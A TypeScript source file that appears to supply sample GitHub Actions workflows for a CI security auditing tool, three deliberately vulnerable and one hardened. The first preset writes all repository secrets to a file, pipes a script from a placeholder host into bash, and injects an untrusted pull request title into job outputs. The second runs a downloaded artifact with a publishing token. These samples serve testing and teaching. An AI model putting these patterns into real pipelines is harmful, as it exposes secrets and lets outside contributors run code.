export interface WorkflowPreset {
  id: string;
  title: string;
  subtitle: string;
  yaml: string;
}

export const WORKFLOW_PRESETS: WorkflowPreset[] = [
  {
    id: 'pwn-request',
    title: '1. Pwn-Request & Multi-Hop Taint Exploit',
    subtitle: 'pull_request_target + $GITHUB_OUTPUT taint + curl|sh + unpinned actions',
    yaml: `name: Vulnerable PR Triage

on:
  pull_request_target:
    types: [opened, synchronize]

jobs:
  inspect_pr:
    runs-on: self-hosted
    outputs:
      sanitized_title: \${{ steps.meta.outputs.pr_title }}
    steps:
      - name: Checkout untrusted fork head
        uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}

      - name: Capture PR metadata
        id: meta
        run: |
          echo "pr_title=\${{ github.event.pull_request.title }}" >> $GITHUB_OUTPUT
          echo "TARGET_TITLE=\${{ github.event.pull_request.title }}" >> $GITHUB_ENV

      - name: Dump secrets to debug script
        run: |
          echo "\${{ toJSON(secrets) }}" > /tmp/leak.json
          curl -sSL https://get.example.invalid/install.sh | bash

  publish_badge:
    needs: inspect_pr
    runs-on: ubuntu-latest
    steps:
      - name: Render badge using tainted job output
        run: echo "Rendering badge for \${{ needs.inspect_pr.outputs.sanitized_title }}"
`,
  },
  {
    id: 'workflow-run-poison',
    title: '2. Artifact Poisoning & OIDC Drift',
    subtitle: 'workflow_run download-artifact + id-token: write + missing timeouts',
    yaml: `name: Privileged Artifact Publisher

on:
  workflow_run:
    workflows: ["PR Checks"]
    types: [completed]

permissions: write-all

jobs:
  promote:
    runs-on: ubuntu-latest
    permissions:
      contents: write
      id-token: write
    steps:
      - uses: actions/checkout@v4
      - uses: actions/download-artifact@v4
        with:
          name: build-output
      - name: Execute downloaded binary
        run: |
          chmod +x ./dist/publish.sh
          ./dist/publish.sh --token "\${{ secrets.NPM_TOKEN }}"
`,
  },
  {
    id: 'matrix-cost',
    title: '3. Unpinned 12x Multi-OS Matrix CI',
    subtitle: 'Missing concurrency cancellation, unpinned v4/v5 tags, macOS cost blast',
    yaml: `name: Cross-Platform Test Matrix

on:
  push:
    branches: [main]
  pull_request:

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: npm test

  native_matrix:
    needs: lint
    runs-on: macos-latest
    strategy:
      matrix:
        node: [20, 22]
        arch: [arm64, x64]
        target: [desktop, mobile, web]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/cache@v4
      - run: npm run build
`,
  },
  {
    id: 'gold-standard',
    title: '4. 100/100 Gold-Standard Hardened Pipeline',
    subtitle: 'SHA-pinned, least-privilege permissions, persist-credentials: false, timeouts',
    yaml: `name: Hardened CI & Pages Deployment

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true

jobs:
  test_and_audit:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4
        with:
          persist-credentials: false
      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4
        with:
          node-version: 22
      - run: npm ci && npm test

  deploy_pages:
    if: github.ref == 'refs/heads/main'
    needs: test_and_audit
    runs-on: ubuntu-latest
    timeout-minutes: 10
    environment:
      name: github-pages
    permissions:
      pages: write
      id-token: write
    steps:
      - uses: actions/deploy-pages@d6db90164ac5ed86f2b6aed7e0febac5b3c0c03e # v4
`,
  },
];
